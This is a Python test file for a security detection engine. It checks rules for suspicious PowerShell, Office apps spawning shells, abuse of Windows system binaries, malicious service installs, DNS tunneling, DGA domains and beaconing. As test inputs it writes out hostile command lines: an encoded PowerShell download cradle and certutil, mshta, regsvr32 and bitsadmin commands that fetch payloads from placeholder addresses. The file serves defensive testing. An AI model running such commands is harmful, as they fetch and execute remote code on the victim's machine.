"""Windows process/service, DNS and beaconing rules: each fires on the attack and stays
quiet on the look-alike benign activity it's most likely to be confused with."""

import base64
from datetime import UTC, datetime, timedelta

import pytest

from app import attack
from app.detection import host_rules as h
from app.detection.base import Event
from app.detection.engine import run_rules
from app.detection.rules import RULES

T0 = datetime(2026, 12, 1, 9, 0, tzinfo=UTC)
_ref = iter(range(10**6))


def proc(
    image: str, cmd: str = "", parent: str = "C:\\Windows\\explorer.exe", minutes: int = 0
) -> Event:
    return Event(
        ref=next(_ref),
        occurred_at=T0 + timedelta(minutes=minutes),
        category="process",
        outcome="success",
        host="WS-07",
        username="jdoe",
        process_name=image,
        parent_process=parent,
        command_line=cmd,
        event_code=4688,
    )


def dns(name: str, *, src="10.0.5.21", rcode="NOERROR", seconds=0, qtype="A") -> Event:
    return Event(
        ref=next(_ref),
        occurred_at=T0 + timedelta(seconds=seconds),
        category="dns",
        outcome="success" if rcode == "NOERROR" else "failure",
        src_ip=src,
        query_name=name,
        query_type=qtype,
        response_code=rcode,
    )


def conn(dst: str, port: int, seconds: float, src="10.0.5.21") -> Event:
    return Event(
        ref=next(_ref),
        occurred_at=T0 + timedelta(seconds=seconds),
        category="network",
        outcome="allowed",
        src_ip=src,
        dst_ip=dst,
        dst_port=port,
    )


def ids(alerts) -> list[str]:
    return [a.rule_id for a in alerts]


PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"


# --- WIN-001 --------------------------------------------------------------------------


def test_encoded_powershell_is_decoded_and_flagged():
    hidden = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.200/a')"
    b64 = base64.b64encode(hidden.encode("utf-16-le")).decode()
    [alert] = h.suspicious_powershell([proc(PS, f"powershell.exe -nop -w hidden -enc {b64}")])
    assert alert.rule_id == "WIN-001"
    assert alert.details["decoded_command"] == hidden
    assert alert.details["indicators"][0] == "encoded command"
    assert "download cradle (in decoded command)" in alert.details["indicators"]


@pytest.mark.parametrize(
    "cmd",
    [
        "powershell.exe -NoProfile -File C:\\Scripts\\backup.ps1",  # admin script
        "powershell.exe Get-Service | Where Status -eq Running",
        "powershell.exe -ExecutionPolicy Bypass -File C:\\Program Files\\Vendor\\setup.ps1",
    ],
)
def test_routine_powershell_is_not_flagged(cmd):
    assert h.suspicious_powershell([proc(PS, cmd)]) == []


def test_hidden_window_plus_policy_bypass_is_flagged_without_encoding():
    [alert] = h.suspicious_powershell(
        [proc(PS, "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File x.ps1")]
    )
    assert {"hidden window", "execution policy bypass"} <= set(alert.details["indicators"])


# --- WIN-002 --------------------------------------------------------------------------


def test_word_starting_powershell_is_flagged_but_explorer_is_not():
    word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
    alerts = h.office_spawns_shell(
        [
            proc(PS, "powershell -c whoami", parent=word),
            proc("C:\\Windows\\System32\\cmd.exe", "cmd /c dir"),  # parent: explorer
            proc("C:\\Program Files\\Google\\Chrome\\chrome.exe", parent=word),  # not a shell
        ]
    )
    assert ids(alerts) == ["WIN-002"]
    assert "WINWORD.EXE" in alerts[0].details["parent_process"]


# --- WIN-003 --------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("image", "cmd", "technique"),
    [
        (
            "C:\\Windows\\System32\\certutil.exe",
            "certutil -urlcache -split -f http://192.0.2.250/p.exe p.exe",
            "T1105",
        ),
        ("C:\\Windows\\System32\\mshta.exe", "mshta http://192.0.2.250/x.hta", "T1218.005"),
        (
            "C:\\Windows\\System32\\regsvr32.exe",
            "regsvr32 /s /n /u /i:http://192.0.2.250/f.sct scrobj.dll",
            "T1218.010",
        ),
        (
            "C:\\Windows\\System32\\rundll32.exe",
            'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication"',
            "T1218.011",
        ),
        (
            "C:\\Windows\\System32\\bitsadmin.exe",
            "bitsadmin /transfer job http://192.0.2.250/p.exe C:\\Users\\Public\\p.exe",
            "T1197",
        ),
    ],
)
def test_system_binaries_fetching_or_running_code_get_the_specific_technique(image, cmd, technique):
    [alert] = h.system_binary_abuse([proc(image, cmd)])
    assert alert.techniques == (technique,)


@pytest.mark.parametrize(
    ("image", "cmd"),
    [
        ("C:\\Windows\\System32\\certutil.exe", "certutil -hashfile setup.iso SHA256"),
        ("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
        ("C:\\Windows\\System32\\regsvr32.exe", "regsvr32 /s C:\\Program Files\\App\\a.dll"),
    ],
)
def test_ordinary_uses_of_the_same_binaries_are_not_flagged(image, cmd):
    assert h.system_binary_abuse([proc(image, cmd)]) == []


# --- WIN-004 --------------------------------------------------------------------------


def service(name: str, binary: str) -> Event:
    return Event(
        ref=next(_ref),
        occurred_at=T0,
        category="service",
        outcome="success",
        host="SRV-02",
        service_name=name,
        process_name=binary,
        event_code=7045,
    )


def test_services_from_user_folders_or_running_scripts_are_flagged():
    alerts = h.suspicious_service_install(
        [
            service("UpdaterSvc", "C:\\Users\\Public\\updater.exe"),
            service("Helper", "cmd.exe /c powershell -enc AAAA"),
            service("Spooler", "C:\\Windows\\System32\\spoolsv.exe"),  # normal
            service("VendorAgent", '"C:\\Program Files\\Vendor\\agent.exe" --service'),  # normal
        ]
    )
    assert [a.details["service_name"] for a in alerts] == ["UpdaterSvc", "Helper"]
    assert "binary in a user-writable folder" in alerts[0].details["reasons"]
    assert "service runs a script or shell" in alerts[1].details["reasons"]


# --- DNS-001 --------------------------------------------------------------------------


def test_many_encoded_subdomains_to_one_domain_look_like_tunneling():
    chunks = [
        base64.b32encode(f"secret-data-part-{i:03d}".encode()).decode().lower().rstrip("=")
        for i in range(25)
    ]
    events = [dns(f"{c}.exfil.example", seconds=i * 10, qtype="TXT") for i, c in enumerate(chunks)]
    [alert] = h.dns_tunneling(events)
    assert alert.details["domain"] == "exfil.example"
    assert alert.details["distinct_subdomains"] == 25
    assert alert.details["query_types"] == ["TXT"]


def test_ordinary_browsing_and_cdn_hostnames_are_not_tunneling():
    names = ["www.example.com", "mail.example.com", "static.example.net", "api.example.org"]
    cdn = [f"d{i}abc.cloudfront-cdn.example" for i in range(30)]  # short, repetitive labels
    events = [dns(n, seconds=i) for i, n in enumerate(names * 10 + cdn)]
    assert h.dns_tunneling(events) == []


def test_tunneling_needs_volume_within_the_window():
    chunks = [f"{'q' * 10}{i:020d}" for i in range(25)]
    spread = [dns(f"{c}.exfil.example", seconds=i * 60) for i, c in enumerate(chunks)]  # 25 min
    assert h.dns_tunneling(spread) == []


# --- DNS-002 --------------------------------------------------------------------------


DGA = [
    "xkqzjvbwtrplmn",
    "qwzxvbnmkjhgfd",
    "plokmijnuhbygv",
    "zxcvbnmasdfghj",
    "mnbvcxzlkjhgfa",
    "rtyuiopqwexcvb",
    "hgfdsazxcvbnmq",
    "lkjhgfdsapoiuy",
    "vbnmzxcqwertyu",
    "ytrewqasdfgzxc",
    "ujmnhytgbvfred",
]


def test_bursts_of_nonexistent_random_domains_look_like_dga():
    events = [dns(f"{d}.com", rcode="NXDOMAIN", seconds=i * 5) for i, d in enumerate(DGA)]
    [alert] = h.dga_domains(events)
    assert alert.details["distinct_domains"] == 11


def test_typos_and_resolving_random_names_are_not_dga():
    # 12 distinct failed lookups (above the 10-domain threshold), but they're short,
    # word-like typos, not generated names.
    typos = [
        "gooogle",
        "exmaple",
        "micorsoft",
        "githbu",
        "yahooo",
        "amazn",
        "linkdin",
        "outlok",
        "faceboook",
        "wikipdia",
        "netflx",
        "redditt",
    ]
    failed = [dns(f"{n}.com", rcode="NXDOMAIN", seconds=i) for i, n in enumerate(typos)]
    resolving = [dns(f"{d}.com", seconds=i) for i, d in enumerate(DGA)]  # these exist
    assert h.dga_domains(failed + resolving) == []


# --- NET-003 --------------------------------------------------------------------------


def test_metronome_like_connections_are_beaconing_even_with_a_missed_beat():
    times = [i * 60 + (i % 3) for i in range(20)]  # every 60s, ±2s jitter
    del times[7]  # one missed check-in
    [alert] = h.beaconing([conn("198.51.100.200", 443, t) for t in times])
    assert alert.details["typical_interval_seconds"] == pytest.approx(60, abs=2)
    assert alert.techniques == ("T1071.001",)  # HTTPS -> Web Protocols


def test_human_browsing_is_irregular_and_not_beaconing():
    times = [0, 5, 7, 95, 101, 340, 342, 600, 1100, 1105, 1500, 1800]
    assert h.beaconing([conn("203.0.113.10", 443, t) for t in times]) == []


def test_rapid_regular_bursts_like_polling_apis_under_the_floor_are_ignored():
    assert h.beaconing([conn("203.0.113.11", 443, i * 2) for i in range(400)]) == []  # 2s


def test_beaconing_on_a_non_web_port_maps_to_the_parent_technique():
    [alert] = h.beaconing([conn("198.51.100.201", 4444, i * 30) for i in range(25)])
    assert alert.techniques == ("T1071",)


# --- mappings -------------------------------------------------------------------------


def test_every_rule_and_alert_technique_is_a_real_attack_technique():
    """No made-up IDs: each mapping must exist in the bundled MITRE ATT&CK data."""
    used = {t for r in RULES for t in r.techniques}
    used |= {t for _, _, _, t in h._LOLBIN_PATTERNS} | {"T1071.001"}
    missing = sorted(t for t in used if not attack.exists(t))
    assert missing == []
    assert attack.technique("T1059.001").name == "Command and Scripting Interpreter: PowerShell"


def test_the_migration_backfill_matches_the_rules_it_snapshots():
    import importlib.util
    from pathlib import Path

    path = next(Path(__file__).parents[1].glob("alembic/versions/*dns_telemetry.py"))
    spec = importlib.util.spec_from_file_location("telemetry_migration", path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    by_id = {r.id: list(r.techniques) for r in RULES}
    for rule_id, techniques in module.EXISTING_RULE_TECHNIQUES.items():
        assert by_id[rule_id] == techniques


def test_the_new_rules_ignore_auth_and_network_only_data():
    """Adding rules must not create alerts from data the old rules already handled."""
    auth = [
        Event(
            ref=next(_ref),
            occurred_at=T0 + timedelta(seconds=i),
            category="auth",
            outcome="success",
            src_ip="10.0.0.9",
            username="ops",
        )
        for i in range(3)
    ]
    assert [a.rule_id for a in run_rules(auth) if a.rule_id[:3] in {"WIN", "DNS"}] == []


# --- demo data --------------------------------------------------------------------------


@pytest.mark.parametrize("seed", [3, 11, 27])
def test_host_telemetry_demo_triggers_each_new_rule_once_and_nothing_else(seed):
    from app.ingest.schema import EventIn
    from app.ingest.synthetic import ALL_FIELDS, generate_host_telemetry

    log = generate_host_telemetry(end=T0 + timedelta(hours=12), seed=seed)
    assert all(list(r) == ALL_FIELDS for r in log.rows)  # one consistent CSV header
    fields = [
        f
        for f in ALL_FIELDS
        if f not in {"timestamp", "category", "outcome", "action", "protocol", "user_agent"}
    ]
    events = []
    for i, r in enumerate(log.rows):
        e = EventIn(**r)  # every row is valid
        events.append(
            Event(
                ref=i,
                occurred_at=e.timestamp,
                category=e.category,
                outcome=e.outcome,
                **{f: getattr(e, f) for f in fields},
            )
        )
    assert sorted(a.rule_id for a in run_rules(events)) == [
        "DNS-001",
        "DNS-002",
        "IOC-001",
        "IOC-001",
        "NET-003",
        "WIN-001",
        "WIN-002",
        "WIN-003",
        "WIN-004",
    ]  # look-alike admin scripts, CDN names and typos in the background raise nothing
